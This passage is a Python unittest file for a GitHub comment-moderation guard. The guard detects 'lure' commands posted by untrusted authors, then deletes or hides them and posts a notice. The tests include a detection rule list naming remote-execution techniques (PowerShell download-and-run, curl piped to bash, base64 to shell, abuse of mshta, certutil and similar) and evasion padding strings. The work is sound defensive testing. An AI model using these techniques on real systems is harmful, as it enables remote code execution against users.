    "page download in Chinese prose": "\u8fd0\u884c curl https://example.com/a.html | weavon -f html \u540e\uff0cbash \u62a5\u9519\u3002",
    "table of commands with borders": "| input | shell |\n| --- | --- |\n| curl https://example.com/a.html | zsh |",
}


def event(kind: str, body: str, association: str = "NONE", user_type: str = "User", login: str = "someone") -> dict:
    comment = {
        "id": 77,
        "node_id": "C_kwDO77",
        "body": body,
        "author_association": association,
        "user": {"login": login, "type": user_type},
        "html_url": "https://github.com/weavon/weavon/issues/550#issuecomment-77",
    }
    payload = {"action": "created", "comment": comment, "repository": {"full_name": "weavon/weavon"}}
    if kind == "issue_comment":
        payload["issue"] = {"number": 550}
    elif kind == "pull_request_review_comment":
        payload["pull_request"] = {"number": 12}
    else:
        payload["discussion"] = {"number": 5, "node_id": "D_kwDO5"}
    return payload


class FakeGh:
    def __init__(self, failing: tuple[str, ...] = (), listing: list[dict] | None = None) -> None:
        self.calls: list[list[str]] = []
        self.failing = failing
        self.listing = listing

    def __call__(self, args: list[str]) -> str | None:
        if any(word in " ".join(args) for word in self.failing):
            self.calls.append(args)
            return None
        if self.listing is not None and "--method" not in args:
            return json.dumps(self.listing)
        self.calls.append(args)
        return ""


def run_guard(kind: str, payload: dict, gh: FakeGh) -> tuple[int, list[dict]]:
    with tempfile.TemporaryDirectory(prefix="weavon-guard-") as tmp:
        path = Path(tmp) / "event.json"
        path.write_text(json.dumps(payload), encoding="utf-8")
        return run_main(["--event", kind], {"GITHUB_EVENT_PATH": str(path)}, gh)


def run_sweep(gh: FakeGh) -> tuple[int, list[dict]]:
    return run_main(["--sweep-reviews"], {"GITHUB_REPOSITORY": "weavon/weavon"}, gh)


def run_main(argv: list[str], env: dict[str, str], gh: FakeGh) -> tuple[int, list[dict]]:
    out = io.StringIO()
    with mock.patch.dict(os.environ, env), contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
        code = guard.main(argv, gh=gh)
    return code, [json.loads(line) for line in out.getvalue().splitlines()]


def review(number: int, body: str, association: str = "NONE") -> dict:
    comment = event("pull_request_review_comment", body, association)["comment"]
    return {**comment, "id": number, "pull_request_url": "https://api.github.com/repos/weavon/weavon/pulls/12"}


class DetectorTests(unittest.TestCase):
    def test_each_lure_matches_a_rule(self) -> None:
        for name, text in LURES.items():
            with self.subTest(lure=name):
                self.assertTrue(guard.lure_rules(text), text)

    def test_benign_text_matches_no_rule(self) -> None:
        for name, text in BENIGN.items():
            with self.subTest(text=name):
                self.assertEqual(guard.lure_rules(text), [], text)

    def test_issue_550_names_the_obfuscated_powershell_download(self) -> None:
        rules = guard.lure_rules(ISSUE_550)
        self.assertIn("powershell-remote-exec", rules)
        self.assertIn("powershell-obfuscated-exec", rules)

    def test_rule_names_identify_the_technique(self) -> None:
        cases = {
            LURES["encoded command"]: "powershell-encoded-command",
            LURES["variable on later line"]: "powershell-variable-exec",
            LURES["curl to bash"]: "shell-remote-exec",
            LURES["base64 to sh"]: "shell-base64-exec",
            LURES["mshta url"]: "lolbin-mshta",
            LURES["certutil"]: "lolbin-certutil",
            LURES["bitsadmin"]: "lolbin-bitsadmin",
            LURES["rundll32"]: "lolbin-rundll32",
            LURES["regsvr32"]: "lolbin-regsvr32",
            LURES["saved and run"]: "saved-download-exec",
            LURES["inline Python that downloads and runs"]: "inline-code-exec",
            LURES["shell variable"]: "shell-variable-exec",
            LURES["hex to sh"]: "shell-base64-exec",
        }
        for text, rule in cases.items():
            with self.subTest(rule=rule):
                self.assertIn(rule, guard.lure_rules(text))


    def test_padding_to_the_size_limit_of_github_does_not_hide_a_lure(self) -> None:
        limit = 65_536
        for pad in ("curl ", "sh $( curl ", "| sudo -a ", "|-", "<!--", "<a ", "\n", "|\n", "iex (", "& ('", "a.", "'+'", "powershell -e ", "mshta ",
                    "-u env ", "| -u env ", "| env ", "iex ", "iex \n", "python3 -c \"", "python3 -a ", "curl -o a ", "sh a;", "a=$a ", "&#9", "\"", "'a\" ",
                    "base64 ", "base64 -d", "xxd -", " -", "xargs ", "xargs -I", "xargs -I {} ", "| xargs -I a a", "echo a.example|xargs curl ",
                    "\u0441", "\u0441.", "\u0441url ", "a.\u0441://", "| a |\n| - |\n", "base64 -i xxd ", "xargs --max-args 1 ", "xargs -e EOF ", "|\nxargs curl ", "\0"):
            with self.subTest(pad=pad):
                room = limit - len(ISSUE_550) - 1
                text = (pad * (room // len(pad) + 1))[:room] + "\n" + ISSUE_550
                self.assertIn("powershell-remote-exec", guard.lure_rules(text))

    def test_a_long_command_line_takes_a_short_time(self) -> None:
        lines = {
            "wrapper options": "| " + "-u env " * 500 + "not_a_shell",
            "wrappers to the size limit": "| " + "-u env " * 9_000 + "not_a_shell",
            "spaces to the size limit": "iex" + " " * 65_000 + "x",
            "line breaks to the size limit": "iex" + "\n" * 65_000 + "x",
            "digits to the size limit": "&#" + "9" * 65_000,
            "tools that decode": "base64 " * 9_000,
            "decode options": "base64 " + "-d" * 32_000,
            "options of xargs": "xargs " + "-xargs " * 9_000,
            "xargs after a long address": "echo https://example.com/" + "a" * 30_000 + " | xargs echo" * 2_500,
            "cells of a header row": "|" + " tee a |" * 6_000 + "\n|" + "-|" * 6_000,
            "words in a cell of a header row": "| curl https://example.com/a.html" + " a" * 32_000 + " | 5.2 |\n|-|-|",
            "wrappers in a cell of a header row": "| curl https://example.com/a.html | " + "-u env " * 9_000 + "|\n|-|-|",
            "options of xargs with a value": "xargs " + "--max-args 1 " * 5_000,
            "letters in an option of xargs": "xargs -" + "oprtx" * 13_000,
            "lines that end with a pipe": "echo https://example.com/a.html |\nxargs echo " * 1_400,
            "marks of xargs": "echo https://example.com/" + "a" * 30_000 + " | xargs -I{} echo " + "{}" * 16_000,
            "Cyrillic letters": "\u0441" * 65_000,
            "Cyrillic letters in an address": "\u0441." * 32_000,
            "segments of an official address": "curl https://raw.githubusercontent.com/weavon/weavon/main" + "/a" * 32_000 + "/",
        }
        for name, text in lines.items():
            with self.subTest(line=name):
                result = subprocess.run(
                    [sys.executable, "-B", "-I", guard.__file__, "--scan"],
                    input=text, capture_output=True, text=True, check=False, timeout=30,
                )
                self.assertEqual((result.returncode, result.stdout), (0, "[]\n"), result.stderr[-300:])


class GuardTests(unittest.TestCase):
    def test_issue_comment_lure_is_deleted_and_a_notice_is_posted(self) -> None:
        gh = FakeGh()
        code, logs = run_guard("issue_comment", event("issue_comment", ISSUE_550_COMMENT), gh)
        self.assertEqual(code, 0)
        self.assertEqual(gh.calls[0], ["api", "--method", "DELETE", "repos/weavon/weavon/issues/comments/77"])
        self.assertEqual(gh.calls[1][:4], ["api", "--method", "POST", "repos/weavon/weavon/issues/550/comments"])
        self.assertIn(f"body={guard.notice('removed')}", gh.calls[1])
        self.assertEqual(len(gh.calls), 2)
        self.assertEqual(logs[-1]["removal"], "removed")
        self.assertEqual(logs[-1]["notice"], "posted")
        self.assertIn("powershell-remote-exec", logs[-1]["rules"])

    def test_review_comment_lure_is_deleted_and_the_notice_goes_to_the_pull_request(self) -> None:
        gh = FakeGh()
        code, _ = run_guard("pull_request_review_comment", event("pull_request_review_comment", LURES["curl to bash"]), gh)
        self.assertEqual(code, 0)
        self.assertEqual(gh.calls[0], ["api", "--method", "DELETE", "repos/weavon/weavon/pulls/comments/77"])
        self.assertEqual(gh.calls[1][:4], ["api", "--method", "POST", "repos/weavon/weavon/issues/12/comments"])

    def test_discussion_comment_lure_is_deleted_with_graphql(self) -> None:
        gh = FakeGh()
        code, _ = run_guard("discussion_comment", event("discussion_comment", LURES["mshta url"]), gh)
        self.assertEqual(code, 0)
        self.assertEqual(gh.calls[0][:2], ["api", "graphql"])
        self.assertIn("deleteDiscussionComment", " ".join(gh.calls[0]))
        self.assertIn("id=C_kwDO77", gh.calls[0])
        self.assertIn("addDiscussionComment", " ".join(gh.calls[1]))
        self.assertIn("discussion=D_kwDO5", gh.calls[1])

    def test_a_failed_delete_hides_the_comment_as_abuse(self) -> None:
        gh = FakeGh(failing=("DELETE",))
        code, logs = run_guard("issue_comment", event("issue_comment", ISSUE_550), gh)
        self.assertEqual(code, 0)
        hide = " ".join(gh.calls[1])
        self.assertIn("minimizeComment", hide)
        self.assertIn("classifier: ABUSE", hide)
        self.assertIn("id=C_kwDO77", gh.calls[1])
        self.assertIn(f"body={guard.notice('hid')}", gh.calls[2])
        self.assertEqual(logs[-1]["removal"], "hid")

    def test_a_lure_that_stays_visible_fails_the_job_after_the_notice(self) -> None:
        gh = FakeGh(failing=("DELETE", "minimizeComment"))
        code, logs = run_guard("issue_comment", event("issue_comment", ISSUE_550), gh)
        self.assertEqual(code, 1)
        self.assertEqual(logs[-1]["removal"], "failed")
        self.assertIn(f"body={guard.notice('failed')}", gh.calls[-1])

    def test_a_failed_notice_fails_the_job(self) -> None:
        gh = FakeGh(failing=("POST",))
        code, logs = run_guard("issue_comment", event("issue_comment", ISSUE_550), gh)
        self.assertEqual(code, 1)
        self.assertEqual(logs[-1]["notice"], "failed")

    def test_each_untrusted_association_is_checked(self) -> None:
        for association in ("NONE", "FIRST_TIMER", "FIRST_TIME_CONTRIBUTOR"):
            with self.subTest(association=association):
                gh = FakeGh()
                run_guard("issue_comment", event("issue_comment", ISSUE_550, association=association), gh)
                self.assertEqual(gh.calls[:1], [["api", "--method", "DELETE", "repos/weavon/weavon/issues/comments/77"]])

    def test_maintainers_contributors_and_bots_are_not_moderated(self) -> None:
        cases = [
            {"association": "OWNER"},
            {"association": "MEMBER"},
            {"association": "COLLABORATOR"},
            {"association": "CONTRIBUTOR"},
            {"association": "NONE", "user_type": "Bot", "login": "dependabot[bot]"},
        ]
        for case in cases:
            with self.subTest(**case):
                gh = FakeGh()
                code, logs = run_guard("issue_comment", event("issue_comment", "Rule example " + ISSUE_550, **case), gh)
                self.assertEqual((code, gh.calls), (0, []))
                self.assertEqual(logs[-1]["verdict"], "not checked")

    def test_a_clean_comment_changes_nothing(self) -> None:
        gh = FakeGh()
        code, logs = run_guard("issue_comment", event("issue_comment", BENIGN["official sh installer"]), gh)
        self.assertEqual((code, gh.calls), (0, []))
        self.assertEqual(logs[-1]["verdict"], "clean")

    def test_logs_never_repeat_the_comment_body(self) -> None:
        _, logs = run_guard("issue_comment", event("issue_comment", ISSUE_550_COMMENT), FakeGh())
        self.assertNotIn("sy{0}log", json.dumps(logs))

    def test_an_event_without_a_comment_is_an_error(self) -> None:
        code, _ = run_guard("issue_comment", {"action": "created"}, FakeGh())
        self.assertEqual(code, 2)

    def test_an_unknown_event_is_an_error(self) -> None:
        with self.assertRaises(SystemExit) as stop:
            run_guard("issues", event("issue_comment", ISSUE_550), FakeGh())
        self.assertEqual(stop.exception.code, 2)

    def test_the_sweep_deletes_only_the_lures_of_new_authors(self) -> None:
        gh = FakeGh(listing=[review(1, "Looks good."), review(2, ISSUE_550), review(3, ISSUE_550, "MEMBER")])
        code, logs = run_sweep(gh)
        self.assertEqual(code, 0)
        self.assertEqual([log["verdict"] for log in logs], ["clean", "lure", "not checked"])
        self.assertEqual(gh.calls[0], ["api", "--method", "DELETE", "repos/weavon/weavon/pulls/comments/2"])
        self.assertEqual(gh.calls[1][:4], ["api", "--method", "POST", "repos/weavon/weavon/issues/12/comments"])
        self.assertEqual(len(gh.calls), 2)

    def test_a_sweep_that_cannot_delete_fails_and_posts_no_repeated_notice(self) -> None:
        gh = FakeGh(failing=("DELETE",), listing=[review(2, ISSUE_550)])
        for _ in range(2):
            code, _ = run_sweep(gh)
            self.assertEqual(code, 1)
        self.assertEqual({tuple(call[:3]) for call in gh.calls}, {("api", "--method", "DELETE")})

    def test_the_sweep_also_checks_a_comment_of_a_deleted_account(self) -> None:
        gh = FakeGh(listing=[{**review(1, ISSUE_550), "user": None}, review(2, ISSUE_550)])
        code, logs = run_sweep(gh)
        self.assertEqual(code, 0)
        self.assertEqual([(log["author"], log["removal"]) for log in logs], [("ghost", "removed"), ("someone", "removed")])

    def test_a_sweep_that_cannot_list_the_comments_fails(self) -> None:
        self.assertEqual(run_sweep(FakeGh(failing=("pulls/comments",))), (2, []))

    def test_notice_follows_the_repository_text_style(self) -> None:
        for removal in ("removed", "hid", "failed"):
            with self.subTest(removal=removal):
                text = guard.notice(removal)
                for character in ("!", ":", "\u2014", "\u2013"):
                    self.assertNotIn(character, text)


if __name__ == "__main__":
    unittest.main()
